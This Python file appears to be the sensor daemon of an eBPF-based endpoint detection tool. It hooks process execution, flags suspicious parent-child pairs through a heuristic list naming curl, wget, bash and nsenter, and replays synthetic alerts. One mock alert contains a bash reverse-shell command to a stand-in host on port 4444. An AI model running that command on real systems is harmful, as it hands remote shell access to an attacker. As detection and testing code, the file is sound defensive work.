"""
ebpf_sensor.py — eBPF Sensor Daemon for Agentic EDR
====================================================
Collects real-time kernel telemetry via eBPF and pushes structured
EDRAlert events to the EDRHyperKernel.

This implements the sensor design from APT_DEFENSE_IMPLEMENTATION.md Step 1 & 2.

Requirements:
  - Linux kernel >= 4.7
  - bcc library: pip install bcc  (also: apt install bpfcc-tools linux-headers-$(uname -r))
  - Root privileges (sudo) to attach eBPF probes

Usage:
  sudo python3 ebpf_sensor.py

In environments without bcc (dev machines, containers without CAP_BPF), a
MockSensor is used automatically for testing the downstream pipeline.
"""

from __future__ import annotations

import asyncio
import os
import time
from dataclasses import dataclass

# ---------------------------------------------------------------------------
# eBPF C Program — hooks execve to capture process spawn events
# ---------------------------------------------------------------------------

BPF_PROGRAM = r"""
#include <uapi/linux/ptrace.h>
#include <linux/sched.h>

struct event_t {
    u32 pid;
    u32 ppid;
    char comm[16];
    char pcomm[16];
    char args[128];
};
BPF_PERF_OUTPUT(events);

int trace_execve(struct pt_regs *ctx, const char __user *filename,
                 const char __user *const __user *argv,
                 const char __user *const __user *envp) {
    struct event_t ev = {};
    struct task_struct *task = (struct task_struct *)bpf_get_current_task();

    ev.pid = bpf_get_current_pid_tgid() >> 32;
    ev.ppid = task->real_parent->pid;
    bpf_get_current_comm(&ev.comm, sizeof(ev.comm));
    bpf_probe_read_kernel_str(&ev.pcomm, sizeof(ev.pcomm), task->real_parent->comm);
    bpf_probe_read_user_str(&ev.args, sizeof(ev.args), filename);
    events.perf_submit(ctx, &ev, sizeof(ev));
    return 0;
}
"""

# ---------------------------------------------------------------------------
# Heuristics — LotL anomaly detection rules applied before NVSA routing
# ---------------------------------------------------------------------------

# (parent, suspicious_child) pairs: web servers should not spawn shells
LOTL_HEURISTICS: list[tuple[str, str]] = [
    ("nginx",   "bash"),
    ("nginx",   "sh"),
    ("nginx",   "curl"),
    ("apache2", "bash"),
    ("apache2", "sh"),
    ("apache2", "python"),
    ("apache2", "perl"),
    ("httpd",   "bash"),
    ("httpd",   "sh"),
    # Databases should not spawn network tools
    ("mysqld",  "curl"),
    ("mysqld",  "wget"),
    ("postgres","curl"),
    # Container escape patterns
    ("docker",  "nsenter"),
    ("containerd", "bash"),
]

# Commands that are always suspicious regardless of parent
ALWAYS_SUSPICIOUS: set[str] = {"nsenter", "ptrace", "dd"}


# ---------------------------------------------------------------------------
# eBPF Sensor (real, requires bcc + root)
# ---------------------------------------------------------------------------

class EBPFSensor:
    """
    Attaches eBPF probes to the execve syscall and emits structured
    anomaly events to a callback coroutine.

    callback signature: async def on_alert(alert_text, pid, parent_comm, child_comm)
    """

    def __init__(self, callback):
        self._callback = callback
        self._bpf = None

    def _is_suspicious(self, parent: str, child: str) -> bool:
        if child in ALWAYS_SUSPICIOUS:
            return True
        return (parent, child) in LOTL_HEURISTICS

    def _build_alert_text(self, parent: str, child: str, pid: int, ppid: int, args: str) -> str:
        return (
            f"{parent} (PPID={ppid}) spawned suspicious child {child} "
            f"(PID={pid}). Args: {args}"
        )

    def start(self, loop: asyncio.AbstractEventLoop):
        """
        Attach eBPF probes and start the perf buffer polling loop.
        Must be called in a thread (not the asyncio event loop thread)
        because BPF.perf_buffer_poll() is blocking.
        """
        try:
            from bcc import BPF
        except ImportError:
            raise RuntimeError(
                "bcc not installed. Install with: pip install bcc\n"
                "Also requires: apt install bpfcc-tools linux-headers-$(uname -r)"
            )

        print("[eBPF] Compiling and attaching probes...")
        self._bpf = BPF(text=BPF_PROGRAM)
        self._bpf.attach_kprobe(
            event=self._bpf.get_syscall_fnname("execve"),
            fn_name="trace_execve",
        )
        print("[eBPF] Probes attached. Watching process executions...")

        def handle_event(cpu, data, size):
            event = self._bpf["events"].event(data)
            parent = event.pcomm.decode("utf-8", "replace").strip("\x00")
            child = event.comm.decode("utf-8", "replace").strip("\x00")
            pid = event.pid
            ppid = event.ppid
            args = event.args.decode("utf-8", "replace").strip("\x00")

            if self._is_suspicious(parent, child):
                alert_text = self._build_alert_text(parent, child, pid, ppid, args)
                print(f"[eBPF] 🚨 Anomaly: {alert_text}")
                asyncio.run_coroutine_threadsafe(
                    self._callback(
                        alert_text=alert_text,
                        pid=pid,
                        parent_comm=parent,
                        child_comm=child,
                    ),
                    loop,
                )

        self._bpf["events"].open_perf_buffer(handle_event)
        try:
            while True:
                self._bpf.perf_buffer_poll(timeout=100)
        except KeyboardInterrupt:
            print("\n[eBPF] Detaching probes and shutting down.")

    def stop(self):
        if self._bpf:
            self._bpf.cleanup()


# ---------------------------------------------------------------------------
# Mock Sensor (for dev / CI environments without bcc)
# ---------------------------------------------------------------------------

class MockSensor:
    """
    Simulates eBPF telemetry for testing without root privileges or bcc.
    Replays a list of synthetic events with configurable delay.
    """

    SYNTHETIC_EVENTS: list[dict] = [
        {
            "alert_text": "nginx (PPID=1) spawned suspicious child bash (PID=4242). Args: -i >& /dev/tcp/10.0.0.1/4444 0>&1",
            "pid": 4242, "parent_comm": "nginx", "child_comm": "bash",
            "delay": 0.5,
        },
        {
            "alert_text": "apache2 (PPID=2) spawned suspicious child python (PID=4243). Args: /tmp/.x",
            "pid": 4243, "parent_comm": "apache2", "child_comm": "python",
            "delay": 1.5,
        },
        {
            "alert_text": "sshd authenticated session opened for user admin from 192.168.1.10",
            "pid": 9999, "parent_comm": "sshd", "child_comm": "bash",
            "delay": 2.5,
        },
    ]

    def __init__(self, callback, events: list[dict] | None = None):
        self._callback = callback
        self._events = events or self.SYNTHETIC_EVENTS

    async def run(self):
        """Replay synthetic events asynchronously with specified delays."""
        print("[MockSensor] Starting synthetic telemetry replay...")
        for evt in self._events:
            await asyncio.sleep(evt.get("delay", 0.5))
            print(f"[MockSensor] → Emitting: {evt['alert_text'][:80]}")
            await self._callback(
                alert_text=evt["alert_text"],
                pid=evt["pid"],
                parent_comm=evt["parent_comm"],
                child_comm=evt["child_comm"],
            )
        print("[MockSensor] All synthetic events emitted.")


# ---------------------------------------------------------------------------
# Sensor Daemon Runner
# ---------------------------------------------------------------------------

async def run_sensor_daemon(edr_kernel, use_mock: bool = False):
    """
    Launch the sensor daemon and wire it to the EDRHyperKernel.

    Args:
        edr_kernel: An initialised EDRHyperKernel instance.
        use_mock: If True, use MockSensor instead of real eBPF.
    """
    if use_mock or not os.path.exists("/sys/kernel/btf/vmlinux"):
        print("[Sensor] No eBPF environment detected. Using MockSensor.")
        sensor = MockSensor(callback=edr_kernel.handle_telemetry)
        await sensor.run()
    else:
        print("[Sensor] eBPF environment detected. Starting EBPFSensor.")
        sensor = EBPFSensor(callback=edr_kernel.handle_telemetry)
        loop = asyncio.get_event_loop()
        await asyncio.to_thread(sensor.start, loop)


# ---------------------------------------------------------------------------
# Entry Point
# ---------------------------------------------------------------------------

if __name__ == "__main__":
    import sys
    sys.path.insert(0, str(__file__).rsplit("/", 1)[0])
    from edr_hyperkernel import EDRHyperKernel
    import json

    async def main():
        print("\n" + "=" * 60)
        print("  NVSA Agentic EDR — Sensor Daemon")
        print("=" * 60)

        edr = EDRHyperKernel()
        edr.bootstrap_rules()
        edr.bootstrap_mitre_rules()

        # Run with mock sensor (use_mock=False for real eBPF)
        await run_sensor_daemon(edr, use_mock=True)

        print("\n" + "=" * 60)
        print("Final EDR Status:")
        print(json.dumps(edr.status_report(), indent=2))

    asyncio.run(main())
